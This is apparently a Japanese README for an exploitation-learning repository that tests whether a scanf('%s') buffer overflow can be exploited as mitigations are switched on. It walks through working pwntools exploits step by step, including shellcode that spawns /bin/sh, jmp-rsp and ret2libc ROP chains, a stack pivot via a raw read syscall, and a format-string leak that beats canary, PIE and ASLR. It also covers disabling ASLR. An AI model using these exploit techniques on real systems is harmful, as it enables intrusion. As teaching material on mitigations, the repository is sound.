# hello-exploit

> **このリポジトリは、自分で管理する環境での学習・検証のみを目的としています。**
> ここで扱う手法を他者のシステムに対して使用しないでください。

## 必要なツール（Ubuntu 26.04 で確認）

実践編（gdb によるオフセット特定 〜 `exploit.py` での `/bin/sh` 起動）を再現するには、以下をインストールしてください。

```bash
sudo apt update
sudo apt install -y \
  build-essential gdb \
  python3-pwntools \
  checksec \
  python3-ropgadget
```

- **build-essential / gdb** … ビルドとデバッグ（オフセット特定）に使用。
- **python3-pwntools** … `exploit.py` の中核（`ELF` / `ROP` / `process` / ソケット相当の I/O を肩代わり）。
- **checksec** … バイナリの保護状況（Canary / NX / PIE / RELRO）を一覧表示。
- **python3-ropgadget** … `ROPgadget` コマンド。ROP ガジェット探索に使用。

> 任意: `pwndbg`（GDB 拡張）や `one_gadget`（`gem install one_gadget`）があるとさらに楽になります。

## 脆弱な `scanf` は本当に脆弱なのか？

### この hello.c について

まずは題材となるプログラムを見てみましょう。

```c
#include <stdio.h>

int main(void)
{
    char buf[256];

    /* 幅指定なし: 256 バイトを超える入力でスタックバッファオーバーフローする */
    while (scanf("%s", buf) == 1) {
        printf("%s\n", buf);
    }

    return 0;
}
```

標準入力から空白区切りで単語を読み取り、そのまま標準出力に echo するだけの小さなプログラムです。
ビルドして動かすと、たとえば次のように振る舞います。

```console
$ make
$ echo "hello world" | ./hello
hello
world
```

### どこが「脆弱」なのか

問題は `scanf("%s", buf)` の一行です。

`%s` 変換は **空白（スペース・タブ・改行）が現れるまで** 入力を読み続け、読み取った内容を `buf` に書き込みます。
しかし `buf` のサイズは 256 バイトしかありません。`scanf` 側には「何バイトまで書いてよいか」という情報がまったく渡っていないため、
257 バイト以上の連続した文字列を流し込むと、`buf` の領域を超えてスタック上の隣接領域を上書きしてしまいます。
これがいわゆる **スタックバッファオーバーフロー** です。

```console
$ python3 -c 'print("A" * 5000)' | ./hello
```

このように `buf` のサイズを大きく超える入力を与えると、保存されているリターンアドレスなどが破壊され、
古典的には「攻撃者が用意した任意のコードへ実行を奪う（任意コード実行）」ことが原理的に可能になります。
CWE で言えば [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html) に該当する、教科書どおりの欠陥です。

### 正しい書き方

`scanf` を使うなら、変換指定に **フィールド幅** を付けてバッファサイズを超えないようにします。

```c
/* buf[256] に対して、終端 '\0' のぶんを残して最大 255 文字まで */
while (scanf("%255s", buf) == 1) {
    printf("%s\n", buf);
}
```

あるいは `fgets()` のように、読み込む最大バイト数を引数で明示する API を使うほうが安全です。

### ……で、「本当に」脆弱なのか？

ここからが本題です。
「`scanf("%s")` は危険」というのは正しいのですが、**「だから今すぐ任意コード実行できる」とは限りません**。
現代のコンパイラと OS は、こうしたバッファオーバーフローを *悪用しにくく* するための多層的な緩和策を備えているからです。

代表的なものを挙げます。

- **スタックカナリア（Stack Canary / Stack Smashing Protector）**
  関数のリターンアドレス手前に「カナリア」と呼ばれる秘密の値を置き、関数から戻る直前にそれが書き換わっていないか検査します。
  オーバーフローでリターンアドレスを上書きすると途中のカナリアも壊れるため、`*** stack smashing detected ***` で
  プログラムが**異常終了**し、乗っ取りに至る前に止まります。

- **NX bit / DEP（実行不可スタック）**
  スタックやヒープのメモリページに実行権限を与えません。
  たとえバッファに機械語を流し込めても、そこへジャンプした瞬間にクラッシュします（昔ながらの「シェルコードをスタックに置いて実行」は通用しません）。

- **ASLR（アドレス空間配置のランダム化）**
  スタック・ヒープ・共有ライブラリなどの配置アドレスを実行のたびにランダム化します。
  攻撃者は「飛び先のアドレス」を決め打ちできなくなります。

- **FORTIFY_SOURCE / コンパイラ警告**
  `_FORTIFY_SOURCE` やコンパイラの静的検査は、サイズの分かる危険な使い方を検出・置換しようとします。

つまり、同じ脆弱なソースコードでも、**ビルドオプションと実行環境次第で「クラッシュするだけ」にも「乗っ取られる」にもなり得る**のです。
「脆弱なコード」と「実際に悪用可能なコード」は別物であり、その差を埋めている（あるいは埋めきれていない）のがこれらの緩和策、というわけです。

### 自分の環境で確かめてみる

このリポジトリの目的は、その差を**手を動かして観察する**ことです。
まずは現在の環境でどの緩和策が効いているかを確認してみましょう。

```console
# どんな保護付きでビルドされたか（checksec があれば）
$ checksec --file=./hello

# カナリアが有効かどうかは、巨大入力でどう死ぬかでも分かる
$ python3 -c 'print("A" * 5000)' | ./hello
*** stack smashing detected ***: terminated
Aborted (core dumped)
```

緩和策を**意図的に外す**と挙動がどう変わるかも比較できます（教育・検証目的のみ）。

```console
# カナリア無効・実行可能スタック・最適化なしでビルド
$ cc -fno-stack-protector -z execstack -O0 -g -o hello_vuln hello.c

# ASLR を一時的に無効化して実行（検証用。要 root、システム全体に影響）
$ setarch $(uname -m) -R ./hello_vuln
```

このように条件を 1 つずつ変えていくことで、「`scanf("%s")` は脆弱だが、悪用可能かどうかは緩和策との綱引きで決まる」という
セキュリティの実際を体感するのが、このリポジトリのねらいです。

> **注意:** ここで扱う手法は、自分が管理する環境・学習目的に限定してください。
> 緩和策の無効化（特にシステム全体の ASLR 無効化など）はセキュリティを著しく下げるため、検証後は必ず元に戻してください。

### 実践: gdb でオフセットを探し、exploit.py で /bin/sh を起動する

ここからは緩和策を外したバイナリ `hello_vuln` を相手に、**実際に手を動かして** `/bin/sh` を起動するまでを
1 ステップずつ追います。以下のログはこのリポジトリの環境（Ubuntu 26.04 / glibc / GCC 15）で実際に取得したものです。

#### ステップ 0: 脆弱バイナリをビルドして保護状況を確認する

```console
$ make hello_vuln
cc -fno-stack-protector -no-pie -z execstack -O0 -g -o hello_vuln hello.c

$ checksec --file=./hello_vuln
RELRO         STACK CANARY      NX            PIE
Partial RELRO No canary found   NX disabled   No PIE
```

ねらいどおり **カナリア無し / NX 無効（スタックが実行可能）/ PIE 無効（アドレス固定）** です。
3 つの緩和策が同時に外れているので、もっとも素直な「スタックにシェルコードを置いて実行」が成立します。
（通常の `make`（= `hello`）はカナリアも NX も PIE も有効なので、同じ手は通りません。「本当に脆弱か」は、まさにこの差です。）

#### ステップ 1: gdb でオフセットを特定する

リターンアドレスを上書きするまで何バイト必要かを、**循環パターン (cyclic)** で一発特定します。
`a-z` だけのパターンなら空白を含まず、`scanf("%s")` で途中で切れません。

```console
# 重複しない循環パターンを 600 バイト生成
$ python3 -c 'from pwn import *; open("pattern.txt","wb").write(cyclic(600))'

# gdb でクラッシュさせ、ret 直前に [rsp] へ積まれた「戻りアドレス」を見る
$ gdb -q -batch \
    -ex 'run < pattern.txt' \
    -ex 'printf "RIP=%#lx\n", $rip' \
    -ex 'x/gx $rsp' \
    ./hello_vuln
...
Program received signal SIGSEGV, Segmentation fault.
0x000000000040119f in main () at hello.c:13      # main の `ret` 命令
RIP=0x40119f
0x7fffffffdf28: 0x6361617263616171               # ret が飛ぼうとした値
```

`ret` 命令の地点でクラッシュし、スタックトップ `[rsp]` には循環パターンの一部 `0x6361617263616171` が載っています。
この値を `cyclic` に逆引きさせれば、戻りアドレスまでの距離が分かります。

```console
$ python3 -c 'from pwn import *; print(cyclic_find(0x6361617263616171 & 0xffffffff))'
264
```

**オフセット = 264 バイト**。内訳は `buf[256]` + 保存された RBP の 8 バイト = 264 で、その直後が戻りアドレスです。

#### ステップ 2: 攻略方針 ― `jmp rsp` でシェルコードへ飛ぶ

NX が無効なので、スタックに置いたシェルコードをそのまま実行できます。問題は **シェルコードのアドレスをどう知るか**。
ふつうはスタックアドレスのリークが要りますが、ここでは古典的なテクニックで回避します。

> main が `ret` を実行した直後、`RSP` は「戻りアドレスの 1 つ後ろ」＝**シェルコードを置いた場所**を指している。
> だから戻りアドレスを libc 内の **`jmp rsp` ガジェット**にすれば、`RSP` が指す先（シェルコード）へジャンプできる。

```
[ 'A' × 264 ] [ jmp rsp のアドレス(8B) ] [ シェルコード... ]
   buf+RBP        ↑ ret がここを読む        ↑ ret 後の RSP はここを指す
```

`jmp rsp`（バイト列 `ff e4`）は libc に存在します。ASLR を無効化すれば libc ベースは固定なので、
`exploit.py` 内で `/proc/<pid>/maps` から得たベースに加算して実アドレスを得ます。

```console
$ ROPgadget --binary /usr/lib/x86_64-linux-gnu/libc.so.6 | grep ': jmp rsp$'
0x00000000000de5aa : jmp rsp
```

##### `scanf("%s")` 由来の制約

ペイロードは `scanf("%s")` が読む 1 トークンなので、**空白バイト**
（`0x09 0x0a 0x0b 0x0c 0x0d 0x20`）を 1 つでも含むとそこで切れてしまいます。これは 2 か所に効きます。

1. **`jmp rsp` のアドレス** … 空白バイトを含むガジェットは使えない。`exploit.py` は候補を走査し、空白を含まないものを選ぶ。
2. **シェルコード（特にコマンド文字列）** … スペース `0x20` が使えない。
   そこでコマンドのスペースはシェルの `${IFS}`（内部フィールド区切り＝既定で空白）で代用する。
   例: `echo${IFS}PWNED` は `echo PWNED` と等価。

#### ステップ 3: exploit.py で実際に `/bin/sh` を起動する

組み立てを全部担うのが [`exploit.py`](./exploit.py) です。要点は次のとおり。

```python
io = process("./hello_vuln", aslr=False)   # リークが無いので検証用に ASLR 無効化
libc = io.libc                              # /proc/<pid>/maps から自動リベース
jmp_rsp = find_jmp_rsp(libc)                # 空白を含まない jmp rsp を選ぶ

# /bin/sh -c "<コマンド>" を起動するシェルコード（スペースは ${IFS} で回避）
shellcode = asm(shellcraft.execve("/bin/sh",
                 ["/bin/sh", "-c", "id;hostname;echo${IFS}PWNED_BY_HELLO_EXPLOIT"], 0))

payload = flat(b"A" * 264, p64(jmp_rsp), shellcode)
io.sendline(payload)
io.shutdown("send")            # EOF で while ループを抜け、main が ret → jmp rsp → シェルコード
```

実行すると、起動した `/bin/sh` が埋め込んだコマンドを実行し、その出力が返ってきます。

```console
$ python3 exploit.py
[*] libc base = 0x155555200000
[*] jmp rsp   = 0x1555552de5aa
[*] payload len = 453
[+] 起動した /bin/sh の出力:
    uid=1000(takano32) gid=1000(takano32) groups=1000(takano32),4(adm),24(cdrom),...
    atom
    PWNED_BY_HELLO_EXPLOIT
```

`uid=...`（`id`）と `atom`（`hostname`）が返り、最後に `PWNED_BY_HELLO_EXPLOIT` が表示されました。
**`scanf("%s")` のバッファオーバーフロー経由で `/bin/sh` を起動し、任意コマンドを実行できた**ことになります。

> **なぜ「対話シェル」ではなくコマンド埋め込みなのか**
> `hello.c` は `while (scanf(...) == 1)` のループで、抜けるには **EOF** が要ります。
> EOF を送るとプロセスの標準入力も閉じるため、`system("/bin/sh")` のような対話シェルは即終了してしまいます。
> そこで `/bin/sh -c "<コマンド>"` を `execve` し、標準入力に依存しない形で実行結果を可視化しています。

#### 緩和策ごとの「効きめ」まとめ

| 緩和策 | 何を防ぐか | 攻撃側の対抗手段 |
| --- | --- | --- |
| Stack Canary | リターンアドレス書き換えの検知 | カナリア値をリークして同じ値で埋める |
| NX / DEP | スタック上のコード実行 | ret2libc / ROP で既存コードを再利用 |
| ASLR | アドレス決め打ち | アドレスリーク → ベース逆算、または部分上書き |
| PIE | コード領域の固定配置 | コードアドレスのリークが追加で必要 |
| Full RELRO | GOT 上書き | GOT が読み取り専用化、別の手口へ |

この表のとおり、**1 つの緩和策はたいてい単独で破れます**。
逆に言えば、複数を組み合わせて「リークの口」を塞ぐことが防御側の要点になります。
`hello.c` の echo は、まさにその「リークの口」になりかねない、という視点でもう一度ソースを眺めてみてください。

## ASLR を有効にしたら？（exploit_aslr.py）

これまでの `exploit.py` は検証を簡単にするため `aslr=False` で ASLR を無効化していました。
では **ASLR を有効（`/proc/sys/kernel/randomize_va_space = 2`）のまま** 攻略できるでしょうか。
ここがこのリポジトリの「本当に脆弱なのか？」の核心です。実際に調べると、`hello` には**深刻な手詰まり**があります。

### まず手詰まりを確認する ― このプログラムは ASLR にとても強い

```console
# このバイナリには引数設定ガジェットが「pop rbp」しか無い
$ ROPgadget --binary hello_vuln | grep ': pop '
0x000000000040113d : pop rbp ; ret
```

1. **情報リークの口が無い**。`printf("%s\n", buf)`（最適化で `puts(buf)`）は **自分が入力した文字列をそのまま返すだけ**で、
   スタックや libc のアドレスは一切漏れません。書式文字列バグ（`printf(buf)` のような形）もありません。
2. **引数を設定するガジェットがほぼ無い**。`pop rdi` も `pop rsi` も無く（`__libc_csu_init` も glibc 2.34+ で廃止）、
   あるのは `pop rbp` と `leave; ret` 程度。`puts(got)` でリークしようにも第 1 引数 `rdi` を作れません。
3. **書き込みプリミティブが貧弱**。唯一の入力 `scanf("%s")` は **空白（`0x09 0x0a 0x0b 0x0c 0x0d 0x20`）で切れ、1 トークンしか読めない**。
   任意バイト列（NULL や空白を含む構造体）を任意アドレスへ書く、といった芸当ができません。

この 3 つが重なるため、**リークして ret2libc という ASLR 突破の王道が、このバイナリ単体では成立しません**。
「脆弱（バッファオーバーフローは確実にある）」けれども「ASLR 下では簡単には乗っ取れない」――まさに緩和策の綱引きです。

以降、`hello.c` には一切手を加えず、現実の規模のプログラムなら当然持っている ROP ガジェットを `gadgets.S` で補うことで、
A→B→C と段階的に攻略していきます。**結論を先に言えば、最終的には NX・ASLR を両方有効にしても対話シェルまで到達できます**
（ただしその道のりは「素朴に 1 行」ではなく、複数の壁を 1 枚ずつ剥がす作業になります）。

### 突破口 A（堅牢）: NX が無効なら ASLR は無関係にできる

実は今回のビルドは **NX 無効（スタックが実行可能）** です。これを突くと、ASLR があっても **アドレスを 1 つも知らずに** シェルコードを実行できます。

> `main` が `ret` した直後、`RSP` は「戻りアドレスの直後」＝**自分が置いたシェルコードの先頭**を指している。
> だから戻りアドレスを **`jmp rsp`** にすれば、スタックがどこに配置されようと（＝ASLR がどうだろうと）シェルコードへ飛べる。

問題は `jmp rsp`（`ff e4`）が **固定アドレス**で要ること。`exploit.py` は libc 内の `jmp rsp` を使っていたので
libc ベースを知る必要があり、`aslr=False` に頼っていました。そこで、`hello.c` には手を加えず、
**`jmp rsp` を供給する小さな [`gadgets.S`](./gadgets.S) を別途リンク**します（`-no-pie` なのでこのガジェットは固定アドレス）。

```console
$ make hello_vuln_aslr     # hello.c + gadgets.S を no-pie / execstack でリンク
```

こうすると `jmp rsp` は libc ではなくバイナリ内の固定アドレスになり、**libc ベースもスタックアドレスも不要**になります。
[`exploit_aslr.py`](./exploit_aslr.py) は `aslr=False` を付けずに（＝ASLR 有効のまま）これを攻略します。

```python
elf = ELF("./hello_vuln_aslr")
jmp_rsp = elf.sym["gadget_jmp_rsp"]    # no-pie の固定アドレス（ASLR 無関係）
sc = asm(shellcraft.execve("/bin/sh", ["/bin/sh","-c","id;hostname;echo${IFS}PWNED_WITH_ASLR_ON"], 0))
payload = b"A"*264 + p64(jmp_rsp) + sc
io = process("./hello_vuln_aslr")      # ★ ASLR を無効化していない
io.sendline(payload); io.shutdown("send")
```

ポイントは **ペイロードに可変アドレス（libc/スタック）を 1 つも含めない**こと。
固定の `jmp_rsp` とシェルコードだけなので、`scanf("%s")` の空白制約にも引っかからず、ASLR を何度引いても同じペイロードで通ります。

```console
$ cat /proc/sys/kernel/randomize_va_space     # ASLR は有効(2)のまま
2
$ python3 exploit_aslr.py
[*] jmp rsp (fixed) = 0x401184
[+] ASLR 有効のまま起動した /bin/sh の出力:
    uid=1000(takano32) gid=1000(takano32) groups=1000(takano32),4(adm),...
    atom
    PWNED_WITH_ASLR_ON
```

ASLR を有効にしたまま、同じペイロードで何度でもシェルが取れます。

### 突破口 B → C（NX も有効にしたら）: リークして、壁を越えてシェルまで

最後に **NX も有効**にしてみます。スタックのシェルコードは実行できなくなるので、突破口 A は使えません。
残る道は **libc アドレスをリークして ret2libc** だけです。NX を有効にした検証用バイナリを用意します。

```console
$ make hello_vuln_nx        # -z execstack を外す(= NX 有効)。それ以外は同じ
$ checksec --file=./hello_vuln_nx
... NX enabled ... No canary ... No PIE ...
```

#### 1 段目: ASLR 有効のまま libc をリークする（成功する）

`gadgets.S` の `pop rdi` を使い、固定アドレスの `puts@plt` で `puts@got`（＝libc 上の `puts` の実アドレス）を出力させます。

```
[ 'A'×264 ] [ pop rdi ] [ puts@got ] [ puts@plt ] [ main ]
```

`puts(puts@got)` の出力から `libc_base = leak - libc.sym.puts` を計算できます。
`exploit_aslr.py --leak` で、**ASLR を有効にしたままリークが毎回成立**することを確認できます（`hello_vuln_aslr` / `hello_vuln_nx` 共通）。

```console
$ python3 exploit_aslr.py --leak
[+] leaked puts = 0x7c94cba8eb40
[+] libc base   = 0x7c94cb400000  (page-aligned: True)
[*] → ここから system=0x7c94cb45c560, /bin/sh=0x7c94cb5db799 を計算できる
```

> 余談: ここで PTY の **出力後処理 `OPOST`（`\n`→`\r\n` 変換）を無効化し忘れる**と、リーク値の末尾に
> `0x0d` が紛れ込み、ベース計算が `0x0d...` のように狂う。実際に一度ハマったので `termios` で `OPOST` を落としている。
> 真の libc ベースは `0x7f...` 系で、`system`/`/bin/sh` のアドレスに空白バイトは入らず、`scanf("%s")` でも素直に送れる。

#### 2 段目の壁 (1): stdio の EOF は sticky

ret2libc は本質的に **2 ラウンド**（①リーク → ②リーク値で組んだチェーンを送る）必要です。
ところが `hello.c` の `while (scanf("%s", buf) == 1)` には厄介な性質があります。

- ループを抜ける（＝`main` が `ret` して 1 段目チェーンが発火する）には **EOF が必要**。
- そして **stdio の EOF は sticky** ―― 一度 EOF を踏むと、`clearerr(stdin)` するまで以降の `scanf` は
  入力があっても**即 EOF を返す**。実際に確認した：

  ```console
  $ printf 'AAA' | ./repro   # while(scanf) を抜けた直後の状態
  loop-exit r=-1 feof=1      # feof が立っている = 以降 scanf は EOF を返し続ける
  ```

つまりチェーンの最後で `main` に戻しても、再入した `main` の `scanf` は即 EOF を返して終了してしまい、
`scanf` 経由では 2 段目を読み込めません（最小再現でも `main` 復帰後の `HELLO2` はエコーされなかった）。

**突破**: stdio を捨て、**生の `read(2) syscall` で `fd 0` から直接 2 段目を受信**します。
raw な fd は EOF が sticky ではなく（tty なら次の `read` でまた入力を待つ）、おまけに `scanf("%s")` のような
**空白バイト制約も無い**（libc アドレスをそのまま送れる）。`read` を呼ぶには `gadgets.S` の
`pop rax/rdi/rsi/rdx` と `syscall` を使い、読み込んだ 2 段目へ `pop rsp` でスタックを **pivot** します。

```
1 段目: [pad] [puts(puts@got) でリーク] [read(0, .bss, 0x200)] [pop rsp → .bss]
2 段目: read で .bss に届いたチェーンへ pivot して実行
```

strace で実際に `read(0, …)=32`（2 段目を受信）まで到達していることを確認できました。

#### 2 段目の壁 (2): pivot 先で `system()` がスタックを食い潰す

最初は 2 段目を `system("/bin/sh")` にしましたが **`SIGSEGV`**。原因は、`rsp` を `.bss` に pivot したため、
`do_system()` が使うスタックが `.bss` の下の **read-only 領域へ伸びて**落ちることでした（`SEGV_ACCERR`）。

**突破**: スタックをほとんど消費しない **`execve("/bin/sh", …)` の直接 syscall** に変更します。
`execve` はプロセスを置換して戻ってこないため、pivot 先の狭い「スタック」でも問題になりません。

#### そして NX + ASLR 両有効のまま、シェルが取れる

以上を組み合わせた [`exploit_aslr.py --nx`](./exploit_aslr.py) で、**ASLR も NX も有効のまま**対話シェルに到達します。

```console
$ cat /proc/sys/kernel/randomize_va_space   # ASLR 有効
2
$ checksec --file=./hello_vuln_nx | sed -n 2p  # NX enabled / No canary / No PIE
$ python3 exploit_aslr.py --nx
[+] libc base = 0x7f127ea00000
[+] NX+ASLR 両有効のまま取得した /bin/sh の出力(try 0):
    $ uid=1000(takano32) gid=1000(takano32) groups=1000(takano32),4(adm),...
    atom
    PWNED_NX_AND_ASLR
```

`$` プロンプトが返る本物の対話シェルで、`id` / `hostname` / `echo`（スペース込みのコマンド）が動いています。
ASLR はリークで破り、sticky EOF は生 `read` syscall で迂回し、pivot 後のスタック問題は `execve` syscall で回避した――という多段の積み重ねです。

#### 結論: これこそ「本当に脆弱なのか？」への答え

| 構成 | 結果 |
| --- | --- |
| 緩和策なし（`hello_vuln`） | `exploit.py` で一撃。`/bin/sh` 起動 ✅ |
| ASLR 有効・NX 無効（`hello_vuln_aslr`） | 突破口 A（固定 `jmp rsp`）で安定して `/bin/sh` 起動 ✅ |
| ASLR 有効・**NX 有効**（`hello_vuln_nx`） | 突破口 C（リーク→生 read→execve syscall）で対話シェル ✅ |

`scanf("%s")` のバッファオーバーフローは本物で、緩和策を全部盛りにしても**最終的には乗っ取れました**。
ただしその道のりは「素朴に 1 行」ではなく、

1. リークの口が無い → コンパイラ最適化で生えた `puts@plt` を ret2plt で利用、
2. 引数ガジェットが無い → `gadgets.S` で補う（現実の規模のプログラムには元々ある）、
3. EOF が sticky → stdio を捨てて生 `read` syscall、
4. `scanf` の空白制約 → 2 段目を `read` で受けて回避、
5. pivot 先のスタック枯渇 → `system` をやめて `execve` syscall、

と**緩和策と実装ディテールの壁を 1 枚ずつ剥がす**必要がありました。これがタイトル
『脆弱な `scanf` は本当に脆弱なのか？』への実測に基づく答えです――
**「確かに脆弱。ただし“どれだけ脆弱か”は緩和策と入出力の作り込み次第で、難度は桁違いに変わる」**。

> 注意: ここでは学習のため `gadgets.S` で `pop`/`syscall` 等のガジェットを供給しています。
> 逆に言えば、**ガジェットを枯らす／NX・カナリア・PIE・RELRO を全部有効にする／`scanf("%s")` を
> `fgets` 等に直す**といった対策を重ねるほど、同じバグでも悪用は段違いに難しくなります。

## デフォルト防御が全部有効なら？（exploit_default.py）

ここまでは検証のために **緩和策を意図的に外した**バイナリ（`-fno-stack-protector` / `-no-pie` / `-z execstack`）や、
`gadgets.S` でガジェットを補ったバイナリを相手にしてきました。
では、**何も外さずに `make` で作る素の `hello`** ―― 現代のコンパイラ／OS のデフォルト防御が全部効いた状態 ―― はどうでしょうか。

```console
$ make
cc -Wall -o hello hello.c
$ checksec --file=./hello
RELRO           STACK CANARY      NX            PIE
Full RELRO      Canary found      NX enabled    PIE enabled      # 加えて ASLR=2
```

**Full RELRO / Stack Canary / NX / PIE**、さらにシステムの **ASLR** まで全部有効です。
これを `exploit_default.py` で突こうとすると、**2 つの独立した壁**にぶつかり、`hello` 単体では RCE に到達できません。

### 壁 1: Canary がオーバーフローを検知して abort する

`main` には `%fs:0x28` のカナリアが入り、リターン直前に検査されます。gdb で見ると配置はこうです。

```
buf(0x..de20) ... [+264] canary(rbp-8) [+272] saved rbp [+280] saved RIP
canary = 0xc9399aa4debaa100   ← 最下位バイトは設計上つねに 0x00
```

`buf` から saved RIP までは 280 バイト。**間にある canary（264 バイト目）を必ず壊すので**、
リターン時に `__stack_chk_fail` が走って落ちます。

```console
$ python3 exploit_default.py
[1] 400 バイト入力の結果:
    stderr : *** stack smashing detected ***: terminated
    終了    : signal 6 (6=SIGABRT)
```

カナリアを正しい値で埋め直せれば検知を回避できますが、それには**カナリアをリークする**必要があります。

### 壁 2: そもそもリークの口が無い（しかも `scanf` の null 終端が効く）

カナリアの最下位バイトは `0x00` です。`puts`/`printf("%s")` は null で止まるので、素直には漏れません。
古典的な回避は「カナリアの LSB(null) を上書きして上位 7 バイトを後続の出力で漏らす」ですが、
`hello` の入力は `scanf("%s")` ―― **読み込んだトークンを必ず null 終端する**ため、これも封じられます。

```console
[2] canary LSB 上書き後の echo:
    送った本体長: 265        # 'A'*264 + 'B'（B が canary の LSB を上書き）
    echo 本体長 : 265        # echo は入力と同じ長さ
    漏れた canary 上位バイト数: 0   # ← scanf が B の直後に null を書くので、puts はそこで止まる
```

`read(2)` ならトークンを null 終端しないのでこの leak が成立しますが、`scanf("%s")` はしてしまう。
**入力 API の選択が、そのまま攻撃可能性を左右している**わけです。
結果として **カナリアも、PIE ベースも、libc ベースも、ただの 1 バイトも漏れません**
（echo は自分が送った文字列をそのまま返すだけで、書式文字列バグ `printf(buf)` のような真のリーク口もありません）。

### なぜ詰むのか / どうすれば通るのか

リークが取れない以上、防御を 1 枚も剥がせません。

| 防御 | このプログラムでの効き方 |
| --- | --- |
| **Canary** | 上書きすれば検知 abort。リークできないので埋め直せない |
| **PIE** | コードもガジェットも PLT も毎回ランダム。突破口 B/C で使った「固定 `puts@plt`/`jmp rsp`」が**そもそも固定でない** |
| **ASLR** | libc も毎回ランダム。リーク無しでは ret2libc のアドレスを決められない |
| **NX** | スタックのシェルコードは実行不可 |
| **非フォーク** | `hello` は実行のたびに再ランダム化。フォークするサーバなら 1 バイトずつ総当たり（カナリア→PIE→libc）も狙えるが、本プログラムでは entropy が毎回リセットされ非現実的 |

逆に言えば、次のどれか 1 つでもあれば一気に話が変わります。

- **真のリーク口**: `printf(buf)`（書式文字列バグ）があれば `%p` でカナリア・PIE・libc を一度に抜ける。
- **null 終端しない入力**: `read()` / `fgets` で読んでいれば、カナリア LSB 上書きリークが成立する。
- **フォークするサーバ**: カナリア/ASLR が接続をまたいで一定なら、バイト単位の総当たりが現実的になる。

`hello` はそのどれも持たないため、**「バグは本物（クラッシュは確実に起こせる）／しかしデフォルト防御の下では RCE に届かない」**。
ただしこれは「リーク口が無い」ことに強く依存した結論です ―― **次節では、リーク口を 1 つ与えるだけでこの結論が覆ります。**

| 構成 | 結果 |
| --- | --- |
| 緩和策なし（`hello_vuln`） | `/bin/sh` 起動 ✅ |
| ASLR 有効・NX 無効（`hello_vuln_aslr`） | `/bin/sh` 起動 ✅（突破口 A） |
| ASLR 有効・NX 有効（`hello_vuln_nx`、ただし `gadgets.S` 補助） | 対話シェル ✅（突破口 C） |
| **デフォルト防御フル**（`hello`、補助なし） | **リーク口が無く RCE 不可 ❌（abort 止まり）** |

**同じ 1 個のバグでも、緩和策と入出力の作り込みで「一撃」から「事実上不可能」まで連続的に変わる。**
『脆弱な `scanf` は本当に脆弱なのか？』への答えは、**「脆弱。ただし“どれだけ”は文脈しだい」**です。

## では「リークの口」が 1 つでもあったら？（hello_fmt / exploit_fmt.py）

直前の節の結論は「**リークの口が無いから**詰む」でした。では、たった 1 つでもリーク口があると何が起きるのか。
`hello.c` の echo を **1 行だけ**書き換えた [`hello_fmt.c`](./hello_fmt.c) で確かめます。

```c
printf("%s\n", buf);   // 安全版（hello.c）: buf は引数
printf(buf);           // この版（hello_fmt.c）: buf 自身が書式文字列 ＝ 書式文字列バグ
```

ビルドは **デフォルトのまま**（`cc -Wall`）。当然 **Full RELRO / Canary / NX / PIE + ASLR** が全部効いています。
それでも [`exploit_fmt.py`](./exploit_fmt.py) は、この 1 個のリーク口を起点に全部の防御を連鎖的に剥がし、対話シェルまで到達します。

### 手順

1. **書式文字列でリーク**。`%N$p` でスタックを覗き、`while(scanf)` ループのおかげで EOF 無しに何度でも読めます。
   較正の結果、**カナリアは `%39$`**、**libc 上の戻りアドレスは `%41$`**（libc ベースから固定オフセット `0x2a601`）でした。

   ```
   送る : %39$p.%41$p
   返り : 0x<canary>.0x<libc_ret>     → libc_base = libc_ret - 0x2a601
   ```

   カナリアの最下位バイトは `0x00`、`%41$` はスタックではない libc アドレス、という健全性チェックで取り違えを防ぎます。

2. **カナリアを保ったままオーバーフロー**。`'A'×264 + リークしたカナリア + saved rbp + ROP` を送ります。
   カナリアを正しい値で埋めるので `__stack_chk_fail` は通過。しかも **カナリア LSB=`0x00` のおかげで `printf(buf)` はそこで止まり**、
   後続の ROP バイト列（`%` を含み得る）を書式として解釈してしまう事故も起きません。

3. **ret2libc**。libc ベースが分かっているので `system` / `"/bin/sh"` / `pop rdi` を解決し、saved RIP に `system("/bin/sh")` を仕込みます。

4. **PTY のソフト EOF（Ctrl-D）でループを抜けて発火**。`fd 0` は開いたままなので、起動した `/bin/sh` はそのまま対話できます。

```console
$ cat /proc/sys/kernel/randomize_va_space   # ASLR 有効
2
$ make hello_fmt && python3 exploit_fmt.py  # cc -Wall（デフォルト防御フル）
[+] leaked canary = 0x2e948795c5372b00
[+] libc base     = 0x7fe22b000000
[+] デフォルト防御フル(Canary/NX/PIE/Full RELRO/ASLR)を破って得たシェル(try 0):
    $ uid=1000(takano32) gid=1000(takano32) groups=1000(takano32),4(adm),...
    atom
    PWNED_FULL_MITIGATION
    $
```

5 回連続で安定して取れます（カナリアや libc アドレスに空白バイトが混じる引きだけ自動リトライ）。

### 教訓

| 防御 | hello（リーク口なし） | hello_fmt（`printf(buf)` 1 個だけ追加） |
| --- | --- | --- |
| Canary | 上書き検知で abort、漏らせない | `%39$p` で**リーク**して埋め直し |
| PIE / ASLR | アドレス不明で手も足も出ない | `%41$p` で libc を**リーク**、ret2libc 成立 |
| NX / Full RELRO | （そもそも到達不能） | ret2libc なら無関係 / GOT も触らない |
| 結果 | **RCE 不可 ❌** | **対話シェル ✅** |

**緩和策（Canary/NX/PIE/RELRO/ASLR）は「リークが無いこと」を前提に強い。** たった 1 つの情報漏えい
（`printf(buf)` のような書式文字列バグ、未初期化メモリの出力、`%s` 用の引数取り違え等）が空くだけで、
それらは一枚残らず迂回されます。**だから防御側は「メモリ破壊バグ」と同じくらい「情報漏えい」を塞ぐことが重要**――
というのが、`hello` と `hello_fmt` の対比から得られる最大の学びです。

> 裏を返せば `hello.c` 本体（`printf("%s\n", buf)`）は、オーバーフローこそ残るものの**リーク口を与えていない**点は正しい。
> 修正すべきは依然として `scanf("%255s", buf)`（または `fgets`）ですが、出力側を `printf(buf)` にしないことも同じくらい大事です。

## あらゆる `hello` パターンの検証マトリクス

ここまでの実験に加えて、**入力 API・出力（リーク面）・防御・バックドアの有無**を変えた `hello` の変種を
ひととおり作って実機検証しました。`make variants` で全部ビルドできます。結論を 1 枚にまとめると次のとおり。

| バイナリ | hello.c との違い | 防御 | 結果（実測） | PoC |
| --- | --- | --- | --- | --- |
| `hello_vuln` | （同じ）緩和策を外しただけ | なし | シェルコードで一撃 ✅ | `exploit.py` |
| `hello_vuln_aslr` | + `gadgets.S` | ASLR / NX 無効 | 固定 `jmp rsp` で ✅ | `exploit_aslr.py` |
| `hello_vuln_nx` | + `gadgets.S` | ASLR / **NX 有効** | リーク→read→execve で対話シェル ✅ | `exploit_aslr.py --nx` |
